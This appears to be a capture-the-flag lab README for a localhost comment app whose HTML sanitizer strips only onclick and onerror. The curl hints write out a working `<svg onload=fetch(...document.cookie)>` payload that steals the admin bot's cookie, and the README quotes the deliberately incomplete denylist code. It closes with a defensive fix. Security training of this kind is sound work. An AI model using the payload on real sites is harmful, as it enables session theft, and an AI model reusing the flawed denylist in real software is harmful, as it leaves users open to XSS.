# Sanitizer Bypass — Easy

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Easy — incomplete attribute denylist on top of a tag allowlist

## Real-World Context

Allowlisting tags (only permit `<b>`, `<i>`, `<a>`, etc.) is the right
instinct and fails closed — but plenty of real sanitizers then layer a
*denylist* on top for attributes, rather than allowlisting attributes
too. Denylists are exactly as incomplete as everywhere else in this
project — there are dozens of event-handler attributes
(`onload`, `onerror`, `onclick`, `onfocus`, `ontoggle`, `onanimationstart`,
and more), and missing even one on an otherwise-"safe" allowed tag is a
full bypass.

## Objective

CommentCraft allows `<b>`, `<i>`, `<u>`, `<a>`, `<svg>`, and `<details>`
tags, and strips `onclick`/`onerror` from them. Find the event
attribute it forgot.

Flag: `FLAG{sanitizer_bypass_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11301
```

Visit: `http://localhost:11301`

## Tools to Use

- **Burp Suite** (Repeater) — post candidate payloads, inspect exactly
  what survives sanitization
- **curl** — post the payload and trigger/poll the review

## Hints

1. `<svg>` is on the allowed tag list. `onclick` and `onerror` get
   stripped from it — confirm that first.
2. `onload` fires on `<svg>` with zero interaction, same as in the
   earlier reflected/stored XSS labs — and it's not in this sanitizer's
   denylist at all.

## Curl Hints

```bash
curl -s -X POST http://localhost:11301/comments \
  --data-urlencode 'content=<svg onload=fetch("/exfil?stolen="+document.cookie)>'

curl -s http://localhost:11301/flag-for-review
sleep 2
curl -s http://localhost:11301/check-solve
```

## What's Actually Happening (read after solving)

```js
const STRIPPED_ATTRS = ['onclick', 'onerror'];   // 🚨 incomplete
```

Attribute denylisting has the exact same fundamental weakness as tag
denylisting — there's no way to enumerate "every dangerous attribute"
with confidence. The real fix: allowlist attributes too (permit only
`href`, `class`, `title`, etc. — never anything starting with `on`),
or better, use an actively maintained sanitizer library instead of
hand-rolled logic.
